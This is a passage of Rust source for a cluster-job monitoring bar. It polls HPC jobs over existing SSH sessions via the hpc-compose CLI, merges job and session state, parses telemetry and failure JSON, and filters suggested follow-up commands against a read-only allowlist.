        .filter(|j| !j.terminal && !j.carried_forward)
    {
        seen.forget_job_seen(job.profile.as_deref(), job.remote.as_deref(), &job.job_id);
        seen.forget_known_terminal_job(job.profile.as_deref(), job.remote.as_deref(), &job.job_id);
        job.seen = false;
    }
    let mut jobs = deduplicate_job_cards(jobs);
    for job in &mut jobs {
        job.actions = job_actions(job);
        // Working fields of this poll, not part of the written snapshot.
        job.project_match = 0;
        job.carried_forward = false;
    }
    // Summarize arrays and detect transitions against the full uncapped job list
    // before bounding `snapshot.json`, so array headers reflect full task counts
    // and newly finished jobs never slip past alerting under the terminal cap.
    summarize_arrays(&mut jobs);

    let new_transitions = detect_transitions_with_known_terminals(
        previous.as_ref(),
        &jobs,
        &baselined,
        &seen.known_terminal_jobs,
        now,
    );
    // Persist all observed terminal job keys (including those about to be dropped
    // by `bound_snapshot_jobs`) so later acks or transient sibling poll failures
    // never raise phantom alerts for previously dropped historical jobs.
    for job in jobs.iter().filter(|j| j.terminal) {
        seen.mark_known_terminal_job(job.profile.as_deref(), job.remote.as_deref(), &job.job_id);
    }
    let new_session_transitions = detect_session_transitions_with_history(
        previous.as_ref(),
        &sessions,
        &jobs,
        &seen.last_definite_session_freshness,
        now,
    );
    for session in &sessions {
        seen.record_definite_session_freshness(
            &session.profile,
            &session.login_host,
            session.freshness,
        );
    }

    bound_snapshot_jobs(&mut jobs, now);
    let transitions = retain_transitions(&new_transitions, previous.as_ref(), &jobs, now);
    let session_transitions =
        retain_session_transitions(&new_session_transitions, previous.as_ref(), &sessions, now);

    seen.last_poll_unix = Some(now);
    baselined.extend(polled_projects.iter().cloned());
    // Compute whether the next automatic poll will query each project against
    // the updated job cards and baselined set.
    for (project, status) in registry.projects.iter().zip(&mut project_statuses) {
        if status.state == ProjectPollState::Misconfigured {
            status.automatic_polling = false;
            continue;
        }
        let Some(remote_host) = project.remote.as_deref() else {
            status.automatic_polling = true;
            continue;
        };
        let session_label = project
            .profile
            .clone()
            .unwrap_or_else(|| remote_host.to_string());
        let session_key_id = crate::snapshot::session_key(&session_label, remote_host);
        let first_seen = seen.session_opened_seen_unix.get(&session_key_id).copied();
        let has_active_job_now = !baselined.contains(&project.identity_key())
            || jobs
                .iter()
                .any(|j| !j.terminal && card_belongs_to(j, project));
        status.automatic_polling = keepalive_allows_poll(
            &config.keepalive_policy,
            false,
            has_active_job_now,
            first_seen,
            now,
        )
        .0;
    }
    // Keep the entries of projects not tracked right now: re-adding one must
    // not replay its job history as alerts.
    seen.baselined_projects.extend(baselined);
    let _ = save_seen_state(state_dir, &seen);

    let (worst_attention, mut fleet_freshness, counts) = reduce_fleet(&jobs, &sessions);
    let any_failed = project_statuses.iter().any(|p| p.state.is_failure());
    if any_failed && fleet_freshness != Freshness::AuthRequired {
        // A project that could not be read makes the fleet's picture old even
        // when its cluster has no running job; with nothing read at all,
        // there is no picture.
        fleet_freshness = if polled_projects.is_empty() && jobs.is_empty() {
            Freshness::Offline
        } else {
            fleet_freshness.worst(Freshness::Stale)
        };
    }
    let monitoring_state = reduce_monitoring_state(&project_statuses, &jobs);
    let last_success_unix = project_statuses
        .iter()
        .filter_map(|p| p.last_success_unix)
        .max()
        .or_else(|| previous.as_ref().and_then(|p| p.last_success_unix));
    let snapshot = BarSnapshot {
        schema_version: SNAPSHOT_SCHEMA_VERSION,
        generated_at_unix: now,
        poll_interval_seconds: config.poll_interval_seconds,
        worst_attention,
        fleet_freshness,
        counts,
        jobs,
        sessions,
        coalesced_wake_events: usize::from(wake_jump),
        snoozed_until_unix: seen.active_snooze_until(now),
        next_deferred_release_unix: previous
            .as_ref()
            .and_then(|p| p.next_deferred_release_unix)
            .filter(|&ts| ts > now),
        transitions,
        session_transitions,
        // Alerts released after earlier polls; the alert dispatch that
        // follows this poll adds its own (`notify.rs`).
        banner_alerts: retain_banner_alerts(
            &[],
            previous
                .as_ref()
                .map(|p| p.banner_alerts.as_slice())
                .unwrap_or_default(),
            now,
        ),
        monitoring_state: Some(monitoring_state),
        projects: project_statuses,
        last_success_unix,
        demo: false,
        telemetry_stale_after_seconds: Some(TELEMETRY_STALE_AFTER_SECONDS),
    };
    write_snapshot_atomic(state_dir, &snapshot)?;
    discard_snapshot_set_aside_for_demo(state_dir);
    Ok(PollOutcome {
        snapshot,
        new_transitions,
        new_session_transitions,
    })
}

/// Compares two cards for the same job: fresh observations outrank carried-forward
/// ones; among fresh cards the more specific [`project_match`] wins; among
/// carried-forward cards the newer observation wins.
fn compare_card_rank(candidate: &JobCardSnapshot, kept: &JobCardSnapshot) -> std::cmp::Ordering {
    match (!candidate.carried_forward, !kept.carried_forward) {
        (true, false) => std::cmp::Ordering::Greater,
        (false, true) => std::cmp::Ordering::Less,
        (true, true) => candidate.project_match.cmp(&kept.project_match),
        (false, false) => candidate.observed_at_unix.cmp(&kept.observed_at_unix),
    }
}

/// Merges the cards of all projects into one per job (`profile`, `remote`,
/// job ID; array tasks have IDs of their own), so nothing is counted,
/// compared, or alerted twice. Fresh evidence (observed by this poll) wins
/// over a card carried forward from an earlier one; among fresh cards the
/// project that matches the job most specifically (see [`project_match`])
/// wins; otherwise the first (in `projects.toml` order) stays. A job two
/// projects of equal rank claim is marked `target_ambiguous`: its project root
/// may not be the directory it was submitted from.
fn deduplicate_job_cards(jobs: Vec<JobCardSnapshot>) -> Vec<JobCardSnapshot> {
    let mut out: Vec<JobCardSnapshot> = Vec::with_capacity(jobs.len());
    let mut index_by_key: BTreeMap<String, usize> = BTreeMap::new();
    for job in jobs {
        let key = job.card_key();
        let Some(&index) = index_by_key.get(&key) else {
            index_by_key.insert(key, out.len());
            out.push(job);
            continue;
        };
        let kept = &mut out[index];
        match compare_card_rank(&job, kept) {
            std::cmp::Ordering::Greater => {
                *kept = job;
            }
            std::cmp::Ordering::Less => {}
            std::cmp::Ordering::Equal => {
                if kept.project_key() != job.project_key() {
                    kept.target_ambiguous = true;
                } else {
                    kept.target_ambiguous |= job.target_ambiguous;
                }
            }
        }
    }
    out
}

/// Adds one project's session row, or merges it into the row of another
/// project on the same cluster so every cluster has exactly one row:
/// - when `settings_profile` is `None`, deduplicates by `login_host`;
/// - otherwise deduplicates by `(profile, login_host)`.
///
/// The worse freshness wins (with its note, falling back to the other note),
/// the earliest deadline is kept with its basis, Slurm mail counts if
/// either project configured it, and the first project's root is kept.
fn push_session_row(sessions: &mut Vec<ClusterSessionSnapshot>, row: ClusterSessionSnapshot) {
    let Some(existing) = sessions.iter_mut().find(|s| {
        if row.settings_profile.is_none() && s.settings_profile.is_none() {
            s.login_host == row.login_host
        } else {
            s.profile == row.profile && s.login_host == row.login_host
        }
    }) else {
        sessions.push(row);
        return;
    };
    let row_is_worse = row.freshness.worst_rank() > existing.freshness.worst_rank();
    existing.freshness = existing.freshness.worst(row.freshness);
    existing.note = if row_is_worse {
        row.note.or(existing.note.take())
    } else {
        existing.note.take().or(row.note)
    };
    if let Some(deadline) = row.deadline_unix
        && existing.deadline_unix.is_none_or(|d| deadline < d)
    {
        existing.deadline_unix = Some(deadline);
        existing.deadline_basis = row.deadline_basis;
        existing.deadline_is_estimate = row.deadline_is_estimate;
    }
    existing.notify_email_configured |= row.notify_email_configured;
    // The first project's root stays the sign-in directory.
    if existing.project_root.is_none() {
        existing.project_root = row.project_root;
    }
}

/// Re-emits the previous snapshot's jobs of a project that could not be
/// polled, marked with `freshness` (hollow in every renderer). This keeps the
/// last known state visible during a 2FA gap and stops those jobs from
/// reappearing as "new" (and re-alerting) once the session is back. Each job
/// keeps its `observed_at_unix`, the last time it was actually observed.
/// Only cards `project` produced itself are carried (see
/// [`card_belongs_to`]), so a repeated alias or a failed neighbour never
/// copies another project's jobs.
fn carry_forward_jobs(
    previous: Option<&BarSnapshot>,
    project: &TrackedProject,
    freshness: Freshness,
    seen: &SeenState,
    now: u64,
    jobs_out: &mut Vec<JobCardSnapshot>,
) {
    let Some(previous) = previous else {
        return;
    };
    for job in previous.jobs.iter().filter(|j| card_belongs_to(j, project)) {
        let mut job = job.clone();
        job.freshness = freshness;
        job.carried_forward = true;
        job.seen = job.terminal
            && seen.is_job_seen(job.profile.as_deref(), job.remote.as_deref(), &job.job_id);
        if job.seen {
            job.attention = VisualAttention::None;
        }
        job.snoozed_until_unix = (!job.terminal)
            .then(|| {
                seen.snooze_until(
                    job.profile.as_deref(),
                    job.remote.as_deref(),
                    &job.job_id,
                    now,
                )
            })
            .flatten();
        jobs_out.push(job);
    }
}

/// Session row of `project` on `remote_host`.
fn session_row(
    project: &TrackedProject,
    remote_host: &str,
    freshness: Freshness,
    note: Option<String>,
) -> ClusterSessionSnapshot {
    ClusterSessionSnapshot {
        profile: project
            .profile
            .clone()
            .unwrap_or_else(|| remote_host.to_string()),
        settings_profile: project.profile.clone(),
        login_host: remote_host.to_string(),
        freshness,
        deadline_unix: None,
        deadline_basis: None,
        notify_email_configured: project.notify_email_configured,
        note,
        project_root: Some(project.project_root.display().to_string()),
        deadline_is_estimate: false,
    }
}

/// Seconds an SSH master is assumed to stay open after the last command
/// (`ControlPersist`); the bar cannot read the real value.
const ASSUMED_CONTROL_PERSIST_SECONDS: u64 = 600;

#[allow(clippy::too_many_arguments)]
fn poll_one_project(
    config: &BarConfig,
    project: &TrackedProject,
    previous: Option<&BarSnapshot>,
    baselined: &BTreeSet<String>,
    state_dir: &Path,
    existing_ssh_opts: Option<&str>,
    manual_trigger: bool,
    now: u64,
    project_timeout: Duration,
    seen: &mut SeenState,
    mux_checks: &mut MuxChecks,
    jobs_out: &mut Vec<JobCardSnapshot>,
    sessions_out: &mut Vec<ClusterSessionSnapshot>,
) -> Result<ProjectPoll> {
    if let Some(remote_host) = project.remote.as_deref() {
        // Distinct from `project.alias`: profile-less projects sharing one
        // `login_host` share one session row and one keepalive cap clock.
        let session_label = project
            .profile
            .clone()
            .unwrap_or_else(|| remote_host.to_string());
        let session_key_id = crate::snapshot::session_key(&session_label, remote_host);
        let settings_path = discover_project_settings_path(&project.project_root);
        let mux_key = (
            config.ssh_bin.clone(),
            settings_path.clone(),
            settings_path.as_ref().and_then(|_| project.profile.clone()),
            remote_host.to_string(),
        );
        let mux_timeout = project_timeout.min(SSH_MUX_CHECK_TIMEOUT);
        let mux_live = *mux_checks.entry(mux_key).or_insert_with(|| {
            if let Some(ref settings) = settings_path {
                if let Some(live) = check_ssh_mux_via_remote_status(
                    &config.hpc_compose_bin,
                    &project.project_root,
                    project.profile.as_deref(),
                    remote_host,
                    existing_ssh_opts,
                    state_dir,
                    mux_timeout,
                ) {
                    return live;
                }
                let settings_opts = read_settings_ssh_opts(settings, project.profile.as_deref());
                return check_ssh_mux_local_with_extra_args(
                    &config.ssh_bin,
                    remote_host,
                    &settings_opts,
                    existing_ssh_opts,
                    state_dir,
                    mux_timeout,
                );
            }
            check_ssh_mux_local_with_timeout(
                &config.ssh_bin,
                remote_host,
                existing_ssh_opts,
                state_dir,
                mux_timeout,
            )
        });
        if !mux_live {
            // Clear the session start timestamp so signing back in begins a fresh CapHours window.
            seen.session_opened_seen_unix.remove(&session_key_id);
            let note = "Not signed in: no SSH session is open (nothing was sent)".to_string();
            push_session_row(
                sessions_out,
                session_row(
                    project,
                    remote_host,
                    Freshness::AuthRequired,
                    Some(note.clone()),
                ),
            );
            return Ok(ProjectPoll::Skipped {
                freshness: Freshness::AuthRequired,
                state: ProjectPollState::AuthRequired,
                note,
            });
        }

        let first_seen = *seen
            .session_opened_seen_unix
            .entry(session_key_id.clone())
            .or_insert(now);
        let has_active_job = !baselined.contains(&project.identity_key())
            || previous.is_some_and(|prev| {
                prev.jobs
                    .iter()
                    .any(|j| !j.terminal && card_belongs_to(j, project))
            });
        let (allowed, cap_deadline, basis) = keepalive_allows_poll(
            &config.keepalive_policy,
            manual_trigger,
            has_active_job,
            Some(first_seen),
            now,
        );
        if !allowed {
            let note = format!("keepalive policy '{basis}' paused automatic polling");
            push_session_row(
                sessions_out,
                ClusterSessionSnapshot {
                    deadline_unix: cap_deadline,
                    deadline_basis: Some(basis.to_string()),
                    ..session_row(project, remote_host, Freshness::Stale, Some(note.clone()))
                },
            );
            return Ok(ProjectPoll::Skipped {
                freshness: Freshness::Stale,
                state: ProjectPollState::Paused,
                note: format!("{note}; refresh manually to see new jobs"),
            });
        }

        let mut args = vec![
            "jobs".to_string(),
            "list".to_string(),
            "--with-status".to_string(),
            "--mux-only".to_string(),
            format!("--remote={remote_host}"),
            "--format".to_string(),
            "json".to_string(),
        ];
        if let Some(file) = project.configured_compose_file() {
            args.push("-f".to_string());
            args.push(file.to_string());
        }
        if let Some(profile) = project.profile.as_deref() {
            args.push("--profile".to_string());
            args.push(profile.to_string());
        }
        let fail_closed = build_fail_closed_ssh_opts(existing_ssh_opts);
        let val = run_hpc_compose_json_with_timeout(
            &config.hpc_compose_bin,
            &project.project_root,
            &args,
            Some(&fail_closed),
            state_dir,
            project_timeout,
        )?;
        seen.last_mux_activity_unix
            .insert(session_key_id.clone(), now);
        let persist_deadline = now.saturating_add(ASSUMED_CONTROL_PERSIST_SECONDS);
        let (deadline, deadline_is_estimate) = match cap_deadline {
            Some(cap) if cap <= persist_deadline => (cap, false),
            _ => (persist_deadline, true),
        };
        push_session_row(
            sessions_out,
            ClusterSessionSnapshot {
                deadline_unix: Some(deadline),
                deadline_basis: Some(basis.to_string()),
                deadline_is_estimate,
                ..session_row(project, remote_host, Freshness::Live, None)
            },
        );
        parse_jobs_list_payload(&val, project, seen, now, jobs_out)?;
    } else {
        let mut args = vec![
            "jobs".to_string(),
            "list".to_string(),
            "--with-status".to_string(),
            "--format".to_string(),
            "json".to_string(),
        ];
        if let Some(file) = project.configured_compose_file() {
            args.push("-f".to_string());
            args.push(file.to_string());
        }
        if let Some(profile) = project.profile.as_deref() {
            args.push("--profile".to_string());
            args.push(profile.to_string());
        }
        let val = run_hpc_compose_json_with_timeout(
            &config.hpc_compose_bin,
            &project.project_root,
            &args,
            None,
            state_dir,
            project_timeout,
        )?;
        parse_jobs_list_payload(&val, project, seen, now, jobs_out)?;
    }
    Ok(ProjectPoll::Polled)
}

pub(crate) fn run_hpc_compose_json_with_timeout(
    bin: &str,
    cwd: &Path,
    args: &[String],
    fail_closed_ssh_opts: Option<&str>,
    state_dir: &Path,
    timeout: Duration,
) -> Result<JsonValue> {
    if !cwd.is_dir() {
        bail!("project folder not found: {}", cwd.display());
    }
    let t0 = Instant::now();
    let mut cmd = Command::new(bin);
    cmd.current_dir(cwd).args(args);
    if let Some(ssh_opts) = fail_closed_ssh_opts {
        cmd.env("HPC_COMPOSE_REMOTE_MUX_ONLY", "1")
            .env("HPC_COMPOSE_REMOTE_SSH_OPTS", ssh_opts);
    }
    let out = match run_command_with_timeout(cmd, None, true, timeout) {
        Ok(out) => out,
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => {
            if !cwd.is_dir() {
                bail!("project folder not found: {}", cwd.display());
            }
            let searched = std::env::var("PATH").unwrap_or_default();
            bail!(
                "{bin} not found in PATH (searched: {searched}). Set hpc_compose_bin in ~/.config/hpc-compose-bar/config.toml"
            );
        }
        Err(err) => {
            return Err(err).with_context(|| format!("failed to spawn {bin} in {}", cwd.display()));
        }
    };
    append_audit_entry(
        state_dir,
        &AuditLogEntry {
            ts_unix: now_unix(),
            program: bin.to_string(),
            argv: args.to_vec(),
            exit_code: out.status.and_then(|s| s.code()),
            duration_ms: t0.elapsed().as_millis() as u64,
            note: out.timed_out.then(|| "timeout_killed".to_string()),
        },
    );
    if out.timed_out {
        bail!("{bin} timed out after {}s", timeout.as_secs());
    }
    if !out.status.is_some_and(|s| s.success()) {
        let stderr = String::from_utf8_lossy(&out.stderr);
        bail!(
            "{bin} exited with {:?}: {}",
            out.status.and_then(|s| s.code()),
            stderr.trim()
        );
    }
    let val: JsonValue =
        serde_json::from_slice(&out.stdout).context("failed to parse hpc-compose JSON output")?;
    let schema_v = val
        .get("schema_version")
        .and_then(JsonValue::as_u64)
        .unwrap_or(0);
    if schema_v != 1 {
        bail!("unsupported hpc-compose schema_version {schema_v} (expected 1)");
    }
    Ok(val)
}

fn json_u64(v: &JsonValue, key: &str) -> Option<u64> {
    v.get(key).and_then(JsonValue::as_u64)
}

/// A count or duration that is unknown rather than zero: `0`, a negative
/// number, a fraction, or any other type reads as absent.
fn json_positive_u64(v: &JsonValue, key: &str) -> Option<u64> {
    json_u64(v, key).filter(|n| *n > 0)
}

/// GPU count of a job or service; `0` and counts beyond `u32` read as absent.
fn json_gpu_count(v: &JsonValue, key: &str) -> Option<u32> {
    json_positive_u64(v, key).and_then(|n| u32::try_from(n).ok())
}

fn json_i32(v: &JsonValue, key: &str) -> Option<i32> {
    v.get(key)
        .and_then(JsonValue::as_i64)
        .and_then(|n| i32::try_from(n).ok())
}

fn json_f64(v: &JsonValue, key: &str) -> Option<f64> {
    v.get(key)
        .and_then(JsonValue::as_f64)
        .filter(|n| n.is_finite())
}

/// Sanitized, non-empty string field.
fn json_text(v: &JsonValue, key: &str) -> Option<String> {
    v.get(key)
        .and_then(JsonValue::as_str)
        .map(sanitize_remote_text)
        .filter(|s| !s.is_empty())
}

/// First non-null field among `keys`; lets service rows use either the brief
/// spelling (`name`, `restarts`) or the `ps`/`status` `PsServiceRow` spelling
/// (`service_name`, `restart_count`).
fn first_field<'a>(v: &'a JsonValue, keys: &[&str]) -> Option<&'a JsonValue> {
    keys.iter()
        .find_map(|k| v.get(*k))
        .filter(|field| !field.is_null())
}

fn first_text(v: &JsonValue, keys: &[&str]) -> Option<String> {
    first_field(v, keys)
        .and_then(JsonValue::as_str)
        .map(sanitize_remote_text)
        .filter(|s| !s.is_empty())
}

fn parse_services(item: &JsonValue) -> Vec<ServiceBrief> {
    let Some(rows) = item.get("services").and_then(JsonValue::as_array) else {
        return Vec::new();
    };
    rows.iter()
        .filter_map(|row| {
            let name = first_text(row, &["name", "service_name"])?;
            let status = json_text(row, "status")
                .map(|s| s.to_ascii_lowercase())
                .unwrap_or_else(|| "unknown".to_string());
            let ready = first_field(row, &["ready", "healthy"])
                .and_then(JsonValue::as_bool)
                .unwrap_or(status == "ready");
            let depends_on = match row.get("depends_on") {
                Some(JsonValue::Array(deps)) => deps
                    .iter()
                    .filter_map(JsonValue::as_str)
                    .map(sanitize_remote_text)
                    .collect(),
                // Compose long form: `{ "db": { "condition": "service_healthy" } }`.
                Some(JsonValue::Object(deps)) => {
                    deps.keys().map(|k| sanitize_remote_text(k)).collect()
                }
                _ => Vec::new(),
            };
            Some(ServiceBrief {
                name,
                ready,
                readiness_label: json_text(row, "readiness_label"),
                node: first_text(row, &["node", "nodelist"]),
                depends_on,
                restarts: first_field(row, &["restarts", "restart_count"])
                    .and_then(JsonValue::as_u64)
                    .map_or(0, |n| u32::try_from(n).unwrap_or(u32::MAX)),
                exit_code: first_field(row, &["exit_code", "last_exit_code"])
                    .and_then(JsonValue::as_i64)
                    .and_then(|n| i32::try_from(n).ok()),
                completes_job: row
                    .get("completes_job")
                    .and_then(JsonValue::as_bool)
                    .unwrap_or(false),
                // A negative share is no reading; one above 100 % is capped.
                gpu_util_pct: json_f64(row, "gpu_util_pct")
                    .filter(|pct| *pct >= 0.0)
                    .map(|pct| pct.min(100.0)),
                gpu_count: json_gpu_count(row, "gpu_count"),
                waiting_on: row
                    .get("waiting_on")
                    .and_then(JsonValue::as_array)
                    .map(|names| {
                        names
                            .iter()
                            .filter_map(JsonValue::as_str)
                            .map(sanitize_remote_text)
                            .filter(|name| !name.is_empty())
                            .take(WAITING_ON_MAX)
                            .collect()
                    })
                    .unwrap_or_default(),
                status,
            })
        })
        .collect()
}

/// Unmet dependencies kept per service (`services[].waiting_on`).
const WAITING_ON_MAX: usize = 8;
/// Characters kept of a finding's `title` and `short_summary`, which share
/// the one-line insight row.
const FINDING_LINE_MAX_CHARS: usize = 60;
/// Characters kept of a finding's `summary`.
const FINDING_SUMMARY_MAX_CHARS: usize = 400;

/// Whether `value` is a finding identifier or severity: `^[a-z0-9_]+$`, at
/// most 64 characters.
fn is_finding_ident(value: &str) -> bool {
    !value.is_empty()
        && value.len() <= 64
        && value
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'_')
}

/// Sanitized text field of a finding, cut to `max_chars` with an ellipsis;
/// empty when missing or not a string.
fn finding_text(finding: &JsonValue, key: &str, max_chars: usize) -> String {
    finding
        .get(key)
        .and_then(JsonValue::as_str)
        .map(|text| middle_ellipsis(text, max_chars, false))
        .unwrap_or_default()
}

/// `telemetry.pattern_findings`: the [`PATTERN_FINDINGS_MAX`] most severe
/// findings, payload order among equals. A finding whose `id` or `severity`
/// is not a plain identifier, or that carries no text, is dropped.
fn parse_pattern_findings(t: &JsonValue) -> Vec<PatternFindingBrief> {
    let Some(rows) = t.get("pattern_findings").and_then(JsonValue::as_array) else {
        return Vec::new();
    };
    let ident = |row: &JsonValue, key: &str| {
        row.get(key)
            .and_then(JsonValue::as_str)
            .filter(|value| is_finding_ident(value))
            .map(str::to_string)
    };
    let mut findings: Vec<PatternFindingBrief> = rows
        .iter()
        .filter_map(|row| {
            let finding = PatternFindingBrief {
                id: ident(row, "id")?,
                severity: ident(row, "severity")?,
                title: finding_text(row, "title", FINDING_LINE_MAX_CHARS),
                short_summary: finding_text(row, "short_summary", FINDING_LINE_MAX_CHARS),
                summary: finding_text(row, "summary", FINDING_SUMMARY_MAX_CHARS),
            };
            (!finding.headline().is_empty()).then_some(finding)
        })
        .collect();
    // Stable, so payload order is kept within one severity.
    findings.sort_by_key(PatternFindingBrief::severity_rank);
    findings.truncate(PATTERN_FINDINGS_MAX);
    findings
}

/// Utilization history `key` of the telemetry object `t`: the newest
/// [`GPU_UTIL_HISTORY_MAX`] samples, oldest first, each clamped to 0–100.
/// Non-numeric samples (null) are gaps, never 0 %.
fn util_history(t: &JsonValue, key: &str) -> Vec<Option<u8>> {
    let Some(samples) = t.get(key).and_then(JsonValue::as_array) else {
        return Vec::new();
    };
    let skip = samples.len().saturating_sub(GPU_UTIL_HISTORY_MAX);
    samples
        .iter()
        .skip(skip)
        .map(|sample| {
            sample
                .as_f64()
                .filter(|pct| pct.is_finite())
                .map(|pct| pct.clamp(0.0, 100.0).round() as u8)
        })
        .collect()
}

fn parse_telemetry(item: &JsonValue) -> Option<TelemetryBrief> {
    let t = item.get("telemetry").filter(|v| v.is_object())?;
    Some(TelemetryBrief {
        gpu_util_pct: json_f64(t, "gpu_util_pct"),
        vram_used_gib: gib_field(t, "vram_used"),
        vram_total_gib: gib_field(t, "vram_total"),
        power_w: json_f64(t, "power_w"),
        power_limit_w: json_f64(t, "power_limit_w"),
        cpu_util_pct: json_f64(t, "cpu_util_pct"),
        gpu_util_history: util_history(t, "gpu_util_history"),
        telemetry_uptime_pct: json_f64(t, "telemetry_uptime_pct"),
        gpu_count: json_gpu_count(t, "gpu_count"),
        history_interval_seconds: json_positive_u64(t, "history_interval_seconds"),
        history_end_unix: json_positive_u64(t, "history_end_unix"),
        cpu_util_history: util_history(t, "cpu_util_history"),
        pattern_findings: parse_pattern_findings(t),
        pattern_window_seconds: json_positive_u64(t, "pattern_window_seconds"),
        gpu_sampled_at_unix: json_positive_u64(t, "gpu_sampled_at_unix"),
        cpu_sampled_at_unix: json_positive_u64(t, "cpu_sampled_at_unix"),
    })
}

/// `<base>_gib`, or hpc-compose's integer `<base>_mib` converted to GiB.
fn gib_field(t: &JsonValue, base: &str) -> Option<f64> {
    json_f64(t, &format!("{base}_gib"))
        .or_else(|| json_f64(t, &format!("{base}_mib")).map(|mib| mib / 1024.0))
}

/// Newest verbatim `failure.event_chain` lines kept per job.
const EVENT_CHAIN_MAX: usize = 8;

fn failure_outcome(scheduler_state: &str, exit_code: Option<i32>, signal: Option<&str>) -> String {
    match (exit_code, signal) {
        (Some(code), _) => format!("{scheduler_state} · {}", format_exit_status(code)),
        (None, Some(signal)) => format!("{scheduler_state} · {signal}"),
        (None, None) => scheduler_state.to_string(),
    }
}

/// The first failing service as a timeline row: the checked-in
/// `attention.first_failure` (which carries its timestamp) when present,
/// otherwise the `failure` object's `first_failure_service`/`_node` with the job
/// exit code and an unknown (`0`) timestamp rather than an invented one.
fn first_failure_row(item: &JsonValue, failure: Option<&JsonValue>) -> Option<PostMortemEventRow> {
    if let Some(first) = item
        .pointer("/attention/first_failure")
        .filter(|v| v.is_object())
        && let Some(service) = json_text(first, "service")
    {
        return Some(PostMortemEventRow {
            seq: 0,
            ts_unix: json_u64(first, "at_unix").unwrap_or(0),
            service,
            exit_code: json_i32(first, "exit_code"),
            stop_reason: None,
            node: json_text(first, "node"),
            collateral: false,
        });
    }
    let failure = failure?;
    Some(PostMortemEventRow {
        seq: 0,
        ts_unix: 0,
        service: json_text(failure, "first_failure_service")?,
        exit_code: json_i32(failure, "exit_code"),
        stop_reason: None,
        node: json_text(failure, "first_failure_node"),
        collateral: false,
    })
}

/// Per-subcommand allowlist of safe, strictly read-only long flags for an
/// untrusted `next_command` suggestion: `(value_flags, bool_flags, max_positionals)`.
/// Explicitly excludes file writers (`--html`, `--svg`), target/config
/// overrides (`--remote`, `--profile`, `--archive-root`, `--file`/`-f`,
/// `--settings-file`), session spawners (`--tmux`), confirmation flags
/// (`--yes`/`-y`), and tool overrides (`--*-bin`, `--*-ssh-opts`).
fn safe_next_subcommand_spec(
    subcmd: &str,
) -> Option<(&'static [&'static str], &'static [&'static str], usize)> {
    match subcmd {
        "status" => Some((&["job-id", "format"], &["array", "verify"], 0)),
        "logs" => Some((
            &["job-id", "service", "grep", "since", "lines"],
            &["follow"],
            1,
        )),
        "stats" => Some((
            &["job-id", "format", "window"],
            &["accounting", "summary", "by-phase"],
            0,
        )),
        "debug" => Some((&["job-id", "service", "lines", "format"], &["preflight"], 0)),
        "events" => Some((
            &[
                "job-id", "since", "service", "kind", "attempt", "limit", "format",
            ],
            &[],
            0,
        )),
        "diff" => Some((
            &["jobs", "factor", "job-id", "format"],
            &["by-phase", "against-spec", "fail-on-change"],
            2,
        )),
        "watch" => Some((
            &[
                "job-id",
                "service",
                "lines",
                "watch-mode",
                "hold-on-exit",
                "glyphs",
            ],
            &["readonly"],
            0,
        )),
        _ => None,
    }
}

fn safe_next_flag_value(flag: &str, val: &str) -> bool {
    if val.is_empty() || val.starts_with('-') {
        return false;
    }
    match flag {
        "job-id" => validate_job_id(val).is_ok(),
        "jobs" => val.split(',').all(|id| validate_job_id(id).is_ok()),
        "service" => validate_safe_ident("service", val).is_ok(),
        "lines" | "limit" | "attempt" => val.bytes().all(|b| b.is_ascii_digit()),
        "format" => matches!(val, "text" | "json" | "csv" | "jsonl"),
        "watch-mode" => matches!(val, "auto" | "tui" | "line"),
        "hold-on-exit" => matches!(val, "never" | "failure" | "always"),
        "glyphs" => matches!(val, "auto" | "utf8" | "ascii"),
        _ => true,
    }
}

/// Keeps only a sanitized read-only `hpc-compose …` command whose subcommand
/// and flags belong to the strict per-subcommand allowlist; free-form advice
/// prose, mutating subcommands, short flags, file-writing/target-override/tool
/// flags, and shell metacharacters (`|`, `&`, `;`, `<`, `>`, `$`, quotes, ...)
/// are dropped.
fn safe_next_command(raw: &str) -> Option<String> {
    let cmd = sanitize_remote_text(raw);
    if !cmd
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || b" ._/=:,@+-".contains(&b))
    {
        return None;
    }
    let tokens: Vec<&str> = cmd.split_whitespace().collect();
    if tokens.first().copied() != Some("hpc-compose") {
        return None;
    }
    let subcmd = *tokens.get(1)?;
    let (value_flags, bool_flags, max_positionals) = safe_next_subcommand_spec(subcmd)?;
    let mut positionals = 0usize;
    let mut iter = tokens[2..].iter().copied();
    while let Some(tok) = iter.next() {
        if let Some(long) = tok.strip_prefix("--") {
            if long.is_empty() {
                return None;
            }
            if let Some((name, val)) = long.split_once('=') {
                if !value_flags.contains(&name) || !safe_next_flag_value(name, val) {
                    return None;
                }
            } else if bool_flags.contains(&long) {
                continue;
            } else if value_flags.contains(&long) {
                let val = iter.next()?;
                if !safe_next_flag_value(long, val) {
                    return None;
                }
            } else {
                return None;
            }
            continue;
        }
        if tok.starts_with('-') {
            return None;
        }
        positionals += 1;
        if positionals > max_positionals {
            return None;
        }
        let valid_pos = match subcmd {
            "logs" => validate_safe_ident("service", tok).is_ok(),
            "diff" => validate_job_id(tok).is_ok(),
            _ => false,
        };
        if !valid_pos {
            return None;
        }
    }
    Some(cmd)
}

fn parse_timeline(rows: Option<&JsonValue>) -> Vec<PostMortemEventRow> {
    let Some(rows) = rows.and_then(JsonValue::as_array) else {
        return Vec::new();
    };
    rows.iter()
        .zip(0u64..)
        .filter_map(|(row, idx)| {
            Some(PostMortemEventRow {
                seq: json_u64(row, "seq").unwrap_or(idx),
                ts_unix: first_field(row, &["ts_unix", "at_unix"])
                    .and_then(JsonValue::as_u64)
                    .unwrap_or(0),
                service: json_text(row, "service")?,
                exit_code: json_i32(row, "exit_code"),
                stop_reason: json_text(row, "stop_reason"),
                node: json_text(row, "node"),
                collateral: row
                    .get("collateral")
                    .and_then(JsonValue::as_bool)
                    .unwrap_or(false),
            })
        })
        .collect()
}

/// Outcome of a fallback post-mortem for a job that is still running: its
/// scheduler state (`RUNNING`) is not the outcome of the service failure.
const LIVE_FAILURE_OUTCOME: &str = "service failed · job still running";

/// Maps hpc-compose failure evidence into a [`PostMortemSnapshot`] without
/// inventing causes or advice: the additive `failure` object when present
/// (hpc-compose's `InventoryFailureBrief`, emitted for finished jobs),
/// otherwise (for failed / action-required jobs) the checked-in
/// `attention.first_failure` plus the top attention reason's `evidence` and
/// `next_command`.
fn parse_failure(
    item: &JsonValue,
    scheduler_state: &str,
    terminal: bool,
    wire_attention: &str,
) -> Option<PostMortemSnapshot> {
